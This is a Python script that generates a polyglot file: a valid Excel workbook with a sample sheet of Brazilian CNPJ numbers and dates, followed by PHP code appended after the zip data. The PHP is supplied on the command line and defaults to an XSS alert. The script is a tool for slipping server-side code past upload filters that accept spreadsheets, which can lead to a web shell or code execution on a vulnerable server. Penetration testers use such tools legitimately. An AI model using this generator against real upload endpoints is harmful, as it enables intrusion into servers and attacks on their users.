#!/usr/bin/env python3
# xlsx polyglot: valid Excel 2007+ workbook + payload appended after zip tail.
# Usage: ./gen_xlsx_polyglot.py [out.xlsx] ["<?php ... ?>"]
import sys, io, zipfile
out, php = sys.argv[1] if len(sys.argv) > 1 else "php_real.xlsx", (sys.argv[2] if len(sys.argv) > 2 else '<?php echo "<script>alert(\'XSS\')</script>"; ?>').encode()
b = io.BytesIO()
z = zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED)
z.writestr("[Content_Types].xml", "<Types xmlns='http://schemas.openxmlformats.org/package/2006/content-types'><Default Extension='rels' ContentType='application/vnd.openxmlformats-package.relationships+xml'/><Default Extension='xml' ContentType='application/xml'/><Override PartName='/xl/workbook.xml' ContentType='application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml'/><Override PartName='/xl/worksheets/sheet1.xml' ContentType='application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml'/></Types>")
z.writestr("_rels/.rels", "<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId1' Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument' Target='xl/workbook.xml'/></Relationships>")
z.writestr("xl/workbook.xml", "<workbook xmlns='http://schemas.openxmlformats.org/spreadsheetml/2006/main' xmlns:r='http://schemas.openxmlformats.org/officeDocument/2006/relationships'><sheets><sheet name='Cadastro' sheetId='1' r:id='rId1'/></sheets></workbook>")
z.writestr("xl/_rels/workbook.xml.rels", "<Relationships xmlns='http://schemas.openxmlformats.org/package/2006/relationships'><Relationship Id='rId1' Type='http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet' Target='worksheets/sheet1.xml'/></Relationships>")
_rows = ["<row r='1'><c r='A1' t='inlineStr'><is><t>CNPJ</t></is></c><c r='B1' t='inlineStr'><is><t>Data_Referencia</t></is></c></row>"]
for _i, (_cnpj, _dt) in enumerate([("11.222.333/0001-81", "01/12/2026"), ("12.345.678/0001-90", "15/11/2026"), ("98.765.432/0001-10", "30/10/2026")], start=2):
    _rows.append(f"<row r='{_i}'><c r='A{_i}' t='inlineStr'><is><t>{_cnpj}</t></is></c><c r='B{_i}' t='inlineStr'><is><t>{_dt}</t></is></c></row>")
z.writestr("xl/worksheets/sheet1.xml", "<worksheet xmlns='http://schemas.openxmlformats.org/spreadsheetml/2006/main'><sheetData>" + "".join(_rows) + "</sheetData></worksheet>")
z.close()
open(out, "wb").write(b.getvalue() + b"\n" + php)
print(out, "ok")
